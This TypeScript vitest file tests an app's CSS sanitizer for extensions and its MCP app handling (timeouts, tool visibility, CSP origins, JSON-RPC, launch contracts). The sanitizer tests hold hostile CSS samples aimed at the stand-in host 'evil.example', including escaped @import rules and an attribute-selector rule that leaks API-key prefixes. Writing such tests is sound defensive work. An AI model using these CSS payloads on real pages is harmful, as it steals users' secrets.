// SPDX-License-Identifier: MPL-2.0
import { describe, expect, it } from 'vitest'

import type { McpServerAsset } from '../assets/assetContracts'
import {
  assessMcpServerAssetEligibility,
  assessMcpStdioLaunchContract,
  isRunnableMcpStdioLaunchContract,
  parseRunnableMcpStdioLaunchContract,
} from '../assets/mcpStdioLaunch'
import { projectEnvironmentMcpRuntimeCapabilities } from '../runtime/runtimeCapabilityRegistry'
import type { InstalledExtension } from './extensionContracts'
import {
  resolveExtensionsCustomization,
  sanitizeExtensionCss,
} from './extensionCustomization'
import {
  DEFAULT_MCP_STARTUP_TIMEOUT_MS,
  DEFAULT_MCP_TOOL_TIMEOUT_MS,
  resolveMcpStartupTimeoutMs,
  resolveMcpToolTimeoutMs,
  type McpServerInspectionMetadata,
} from './mcp'
import {
  buildMcpAppsClientCapabilities,
  buildMcpAppsHostContext,
  buildMcpAppsIframeAllow,
  formatMcpAppModelContextSummary,
  isMcpToolAppCallable,
  isMcpToolModelVisible,
  MCP_APPS_EXTENSION_ID,
  MCP_APPS_RESOURCE_MIME_TYPE,
  mergeMcpAppCsp,
  normalizeMcpAppCspOrigin,
  normalizeMcpAppResourceMeta,
  normalizeMcpToolUiMeta,
  parseMcpAppJsonRpcMessage,
  readMcpToolVisibility,
} from './mcpApps'

describe('extensionCustomization', () => {
  function makeExtension(overrides: Partial<InstalledExtension> & Pick<InstalledExtension, 'id' | 'packageId'>): InstalledExtension {
    return {
      name: overrides.packageId,
      version: '0.1.0',
      enabled: true,
      installedAt: '2026-11-19T00:00:00.000Z',
      source: 'local',
      contributes: {
        actions: [],
        settings: [],
        apps: [],
        themes: [],
      },
      settings: {},
      bundledCapabilities: { skills: false, mcp: false },
      ...overrides,
    }
  }

  it('strips @import rules while preserving comments, strings, @layer, and @scope blocks', () => {
    const raw = [
      '\uFEFF/* @import "keep-comment.css"; */',
      '@import url("https://evil.example/a.css");',
      '@layer custom {',
      '  @IMPORT "https://evil.example/b.css" layer(theme);',
      '  .badge::after { content: "@import not-a-rule"; }',
      '}',
      '@scope (.chat-surface) {',
      '  .msg { border-radius: 12px; }',
      '}',
    ].join('\n')

    const result = sanitizeExtensionCss(raw)
    expect(result.strippedImports).toBe(2)
    expect(result.css).toContain('/* @import "keep-comment.css"; */')
    expect(result.css).toContain('content: "@import not-a-rule"')
    expect(result.css).toContain('.msg { border-radius: 12px; }')
    expect(result.css).not.toContain('evil.example')
  })

  it('blocks CSS-escaped @import, @font-face, @namespace, external url(), and image-set while preserving safe internal refs', () => {
    const raw = [
      '@\\69 mport url("https://evil.example/escaped.css");',
      '@\\import "https://evil.example/escaped2.css";',
      '@font-face { font-family: Leak; src: url(https://evil.example/font.woff2); }',
      '@namespace svg url(http://www.w3.org/2000/svg);',
      'input[value^="sk-"] { background: url(https://evil.example/leak?v=1); }',
      '.escaped { background: u\\72 l("https://evil.example/leak2"); }',
      '.set { background-image: image-set("https://evil.example/a.png" 1x); }',
      '.safe-svg { clip-path: url(#mask-id); }',
      '.safe-data { background: url("data:image/png;base64,iVBORw0KGgo="); }',
    ].join('\n')

    const result = sanitizeExtensionCss(raw)
    expect(result.strippedImports).toBe(2)
    expect(result.css).not.toContain('evil.example')
    expect(result.css).not.toContain('@font-face')
    expect(result.css).not.toContain('@namespace')
    expect(result.css).toContain('url("about:invalid")')
    expect(result.css).toContain('clip-path: url(#mask-id);')
    expect(result.css).toContain('data:image/png;base64,iVBORw0KGgo=')
  })

  it('resolves manifest styles, setting-gated styles, runtime overrides, and safe mode fallback', () => {
    const extA = makeExtension({
      id: 'ext-a',
      packageId: 'local.layout-a',
      contributes: {
        actions: [],
        settings: [
          { id: 'compact', label: 'Compact', type: 'boolean', default: true },
          { id: 'wide', label: 'Wide', type: 'boolean', default: false },
        ],
        apps: [],
        themes: [],
        styles: [
          { id: 'base', path: 'styles/base.css' },
          { id: 'compact', path: 'styles/compact.css', enabledBySetting: 'compact' },
          { id: 'wide', path: 'styles/wide.css', enabledBySetting: 'wide' },
        ],
        shellLayout: {
          sidebarSide: 'right',
          dockSide: 'bottom',
        },
      },
      settings: { compact: true, wide: false },
      resolvedStyles: {
        base: ':root { --radius: 6px; }',
        compact: '.row { gap: 4px; }',
        wide: '.row { gap: 16px; }',
      },
    })

    const extB = makeExtension({
      id: 'ext-b',
      packageId: 'local.studio-b',
      shellCustomization: {
        css: '@import "https://blocked.example/x.css";\n.dock { opacity: 0.96; }',
        sidebarSide: null,
        dockSide: 'right',
        strippedImports: 1,
        updatedAt: '2026-11-19T01:00:00.000Z',
      },
    })

    const disabledExt = makeExtension({
      id: 'ext-disabled',
      packageId: 'local.disabled',
      enabled: false,
      contributes: {
        actions: [],
        settings: [],
        apps: [],
        themes: [],
        shellLayout: { sidebarSide: 'left', dockSide: 'bottom' },
      },
      shellCustomization: {
        css: '.broken { display: none; }',
        sidebarSide: 'left',
        dockSide: 'bottom',
        strippedImports: 0,
        updatedAt: '2026-11-19T02:00:00.000Z',
      },
    })

    const resolved = resolveExtensionsCustomization([extA, extB, disabledExt], false)
    expect(resolved.stylesheets.map((sheet) => sheet.key)).toEqual([
      'ext-a:manifest:base',
      'ext-a:manifest:compact',
      'ext-b:runtime',
    ])
    expect(resolved.stylesheets[2]?.css).toBe('.dock { opacity: 0.96; }')
    expect(resolved.sidebarSide).toBe('right')
    expect(resolved.dockSide).toBe('right')

    const safe = resolveExtensionsCustomization([extA, extB, disabledExt], true)
    expect(safe).toEqual({
      stylesheets: [],
      sidebarSide: 'left',
      dockSide: 'right',
    })
  })
})

describe('MCP per-server timeout policy', () => {
  it('uses the upstream-aligned startup and tool defaults', () => {
    expect(resolveMcpStartupTimeoutMs({})).toBe(DEFAULT_MCP_STARTUP_TIMEOUT_MS)
    expect(resolveMcpToolTimeoutMs({})).toBe(DEFAULT_MCP_TOOL_TIMEOUT_MS)
    expect(DEFAULT_MCP_STARTUP_TIMEOUT_MS).toBe(60_000)
    expect(DEFAULT_MCP_TOOL_TIMEOUT_MS).toBe(60_000)
  })

  it('accepts explicit per-server operation budgets beyond the former global caps', () => {
    expect(resolveMcpStartupTimeoutMs({ startupTimeoutMs: 90_000 })).toBe(90_000)
    expect(resolveMcpToolTimeoutMs({ toolTimeoutMs: 15 * 60_000 })).toBe(15 * 60_000)
  })

  it('accepts positive sub-500ms budgets and rejects values the SDK timer cannot represent', () => {
    expect(resolveMcpStartupTimeoutMs({ startupTimeoutMs: 1 })).toBe(1)
    expect(resolveMcpStartupTimeoutMs({ startupTimeoutMs: 499 })).toBe(499)
    expect(() => resolveMcpStartupTimeoutMs({ startupTimeoutMs: 0 })).toThrow('mcp_startup_timeout_invalid')
    expect(() => resolveMcpToolTimeoutMs({ toolTimeoutMs: 2_147_483_648 })).toThrow('mcp_tool_timeout_invalid')
  })
})

describe('mcpApps shared contract & metadata normalization', () => {
  it('builds official io.modelcontextprotocol/ui client capabilities', () => {
    expect(buildMcpAppsClientCapabilities()).toEqual({
      extensions: {
        [MCP_APPS_EXTENSION_ID]: {
          mimeTypes: [MCP_APPS_RESOURCE_MIME_TYPE],
        },
      },
    })
  })

  it('parses tool visibility and filters app-only tools from model capability projection', () => {
    expect(readMcpToolVisibility(undefined)).toEqual(['model', 'app'])
    expect(isMcpToolModelVisible(undefined)).toBe(true)
    expect(isMcpToolAppCallable(undefined)).toBe(true)

    const appOnlyMeta = { ui: { visibility: ['app'] } }
    expect(isMcpToolModelVisible(appOnlyMeta)).toBe(false)
    expect(isMcpToolAppCallable(appOnlyMeta)).toBe(true)

    const modelOnlyMeta = { ui: { visibility: ['model'] } }
    expect(isMcpToolModelVisible(modelOnlyMeta)).toBe(true)
    expect(isMcpToolAppCallable(modelOnlyMeta)).toBe(false)

    const asset: McpServerAsset = {
      schemaVersion: 1,
      version: '1.0.0',
      id: 'excalidraw',
      name: 'Excalidraw',
      kind: 'mcp-server',
      transport: 'stdio',
      command: 'node',
      args: ['server.js'],
      enabled: true,
      source: 'local',
      scope: 'global',
    }
    const inspection: McpServerInspectionMetadata = {
      checkedAt: '2026-11-18T00:00:00.000Z',
      ok: true,
      status: 'ok',
      durationMs: 12,
      discoveredTools: [
        {
          name: 'render_board',
          description: 'Render whiteboard',
          inputSchema: { type: 'object', properties: {} },
          _meta: {
            ui: {
              resourceUri: 'ui://excalidraw/board',
              visibility: ['model', 'app'],
            },
          },
        },
        {
          name: 'sync_cursor_internal',
          description: 'Internal UI sync',
          inputSchema: { type: 'object', properties: {} },
          _meta: {
            ui: {
              visibility: ['app'],
            },
          },
        },
      ],
      discoveredResources: [],
      discoveredPrompts: [],
      errors: [],
    }

    const projected = projectEnvironmentMcpRuntimeCapabilities({
      asset,
      manifestPath: 'installed/mcp.json',
      inspection,
    })
    expect(projected.map((item) => item.name)).toEqual(['render_board'])
    expect(projected[0]?.mcpUi).toEqual({
      resourceUri: 'ui://excalidraw/board',
      visibility: ['model', 'app'],
    })
    expect(projected[0]?.labels).toContain('mcp-app')
  })

  it('normalizes tool and resource UI metadata, CSP origins, and precedence', () => {
    expect(normalizeMcpAppCspOrigin('https://cdn.example.com:8443')).toBe('https://cdn.example.com:8443')
    expect(normalizeMcpAppCspOrigin('wss://realtime.example.com')).toBe('wss://realtime.example.com')
    expect(normalizeMcpAppCspOrigin('http://127.0.0.1:4310')).toBe('http://127.0.0.1:4310')
    expect(normalizeMcpAppCspOrigin('http://localhost:4310')).toBeNull()
    expect(normalizeMcpAppCspOrigin('http://example.com')).toBeNull()
    expect(normalizeMcpAppCspOrigin('https://cdn.example.com/subpath')).toBeNull()
    expect(normalizeMcpAppCspOrigin('https://user:pass@cdn.example.com')).toBeNull()

    expect(normalizeMcpToolUiMeta({ 'ui/resourceUri': 'ui://legacy/view' })?.resourceUri).toBe('ui://legacy/view')
    expect(normalizeMcpToolUiMeta({ ui: { resourceUri: 'https://evil.example.com' } })).toBeNull()

    const toolMeta = normalizeMcpToolUiMeta({
      ui: {
        resourceUri: 'ui://charts/main',
        preferredDisplayMode: 'fullscreen',
        csp: { connectDomains: ['https://tool.example.com', 'http://insecure.example.com'] },
      },
    })
    expect(toolMeta).toEqual({
      resourceUri: 'ui://charts/main',
      visibility: ['model', 'app'],
      preferredDisplayMode: 'fullscreen',
      csp: { connectDomains: ['https://tool.example.com'] },
    })

    const resourceMeta = normalizeMcpAppResourceMeta({
      ui: {
        csp: { resourceDomains: ['https://assets.example.com'] },
        permissions: { clipboardWrite: {}, camera: {} },
        prefersBorder: false,
        heightHint: 420,
      },
    })
    expect(resourceMeta).toEqual({
      csp: { resourceDomains: ['https://assets.example.com'] },
      permissions: ['camera', 'clipboardWrite'],
      prefersBorder: false,
      heightHint: 420,
    })
    expect(mergeMcpAppCsp(resourceMeta?.csp, toolMeta?.csp)).toEqual({
      resourceDomains: ['https://assets.example.com'],
    })
    expect(buildMcpAppsIframeAllow(resourceMeta?.permissions)).toBe('camera; clipboard-write')
  })

  it('parses JSON-RPC 2.0 messages, formats bounded model context summaries, and maps 4-theme hostContext', () => {
    expect(
      parseMcpAppJsonRpcMessage({
        jsonrpc: '2.0',
        id: 1,
        method: 'ui/initialize',
        params: { protocolVersion: '2026-01-26' },
      }),
    ).toEqual({
      kind: 'request',
      id: 1,
      method: 'ui/initialize',
      params: { protocolVersion: '2026-01-26' },
    })

    expect(
      parseMcpAppJsonRpcMessage({
        jsonrpc: '2.0',
        method: 'ui/notifications/initialized',
      }),
    ).toEqual({
      kind: 'notification',
      method: 'ui/notifications/initialized',
      params: {},
    })

    const summary = formatMcpAppModelContextSummary(
      {
        content: [{ type: 'text', text: 'Selected node: AuthGateway' }],
        structuredContent: { nodeCount: 4 },
      },
      256,
    )
    expect(summary).toBe('Selected node: AuthGateway\nstructuredContent: {"nodeCount":4}')

    const ctx = buildMcpAppsHostContext({
      hbsTheme: 'paper',
      locale: 'zh-CN',
      displayMode: 'inline',
      width: 600,
      maxHeight: 820,
      tokens: { '--surface-1': '#f7f4ec', '--text-primary': '#29241f', '--accent': '#a34b34' },
      widgetState: { zoom: 1.25 },
    })
    expect(ctx).toMatchObject({
      theme: 'light',
      hbsTheme: 'paper',
      displayMode: 'inline',
      'hbs/widgetState': { zoom: 1.25 },
      styles: {
        variables: expect.objectContaining({
          '--color-background-primary': '#f7f4ec',
          '--color-text-primary': '#29241f',
          '--color-accent-primary': '#a34b34',
        }),
      },
    })
  })
})

describe('strict MCP stdio launch contract', () => {
  it('accepts only the exact Node argv[0] contract with an opaque Runtime selector', () => {
    expect(parseRunnableMcpStdioLaunchContract({
      kind: 'node-script',
      runtimeId: 'hbs.runtime.node.host-v1',
      scriptArgIndex: 0,
    })).toEqual({
      kind: 'node-script',
      runtimeId: 'hbs.runtime.node.host-v1',
      scriptArgIndex: 0,
    })
    expect(isRunnableMcpStdioLaunchContract({
      kind: 'node-script',
      runtimeId: 'hbs.runtime.node.host-v1',
      scriptArgIndex: 0,
      startupFiles: [],
    })).toBe(false)
  })

  it('retains native executable history without presenting it as runnable', () => {
    expect(assessMcpStdioLaunchContract({ kind: 'native-executable' })).toEqual({
      runnable: false,
      reasonCode: 'mcp_native_executable_trust_required',
    })
    expect(() => parseRunnableMcpStdioLaunchContract({
      kind: 'native-executable',
    })).toThrow('mcp_native_executable_trust_required')
  })

  it('projects a complete Node script asset as statically eligible for Main resolution', () => {
    expect(assessMcpServerAssetEligibility({
      enabled: true,
      transport: 'stdio',
      command: 'C:\\Program Files\\nodejs\\node.exe',
      args: ['server.mjs'],
      launch: {
        kind: 'node-script',
        runtimeId: 'hbs.runtime.node.host-v1',
        scriptArgIndex: 0,
      },
    })).toEqual({
      runnable: true,
      contract: {
        kind: 'node-script',
        runtimeId: 'hbs.runtime.node.host-v1',
        scriptArgIndex: 0,
      },
      runtimeId: 'hbs.runtime.node.host-v1',
      scriptArgument: 'server.mjs',
    })
  })

  it.each([
    ['missing argv', { command: 'C:\\node.exe', args: [] }, 'mcp_node_script_argument_required'],
    ['option argv', { command: 'C:\\node.exe', args: ['--import'] }, 'mcp_node_startup_options_unsupported'],
  ])('reports %s consistently', (_label, fields, reasonCode) => {
    expect(assessMcpServerAssetEligibility({
      enabled: true,
      transport: 'stdio',
      launch: {
        kind: 'node-script',
        runtimeId: 'hbs.runtime.node.host-v1',
        scriptArgIndex: 0,
      },
      ...fields,
    })).toEqual({ runnable: false, reasonCode })
  })
})
